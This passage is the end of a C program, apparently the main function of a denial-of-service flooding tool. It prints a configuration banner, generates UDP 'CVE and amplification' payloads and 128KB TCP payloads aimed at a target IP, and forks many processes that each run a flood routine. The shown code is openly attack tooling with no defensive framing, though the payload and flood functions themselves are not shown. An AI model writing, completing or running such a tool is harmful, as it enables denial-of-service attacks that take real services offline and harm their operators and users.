        printf("║ Conns/thrd : %-35d║\n", TCP_CONN_PER_THREAD);
    }
    printf("║ Sndbuf     : %-33dMB ║\n", SNDBUF_SIZE / 1024 / 1024);
    printf("║ RLIMIT     : %-35d║\n", 2097152);
    printf("╚══════════════════════════════════════════════════╝\n");

    printf("[*] Generating CVE + amplification payloads...\n");
    generate_payloads();
    printf("[+] Loaded %d UDP payloads (80+ CVE/protocol payloads)\n", total_payloads);

    if (cfg.attack_mode != MODE_UDP) {
        generate_tcp_payloads(cfg.ip_target);
        printf("[+] Loaded %d TCP payloads (128KB each)\n", tcp_total_payloads);
    }

    printf("[*] LAUNCHING — %s\n", mode_str(cfg.attack_mode));
    printf("[*] %d processes x %d threads = %d workers\n",
           cfg.num_processes, cfg.threads, cfg.num_processes * cfg.threads);

    for (int i = 0; i < cfg.num_processes; i++) {
        pid_t pid = fork();
        if (pid == 0) { run_flood(&cfg, i); exit(0); }
    }
    for (int i = 0; i < cfg.num_processes; i++) wait(NULL);

    printf("[+] Complete.\n");
    return 0;
}
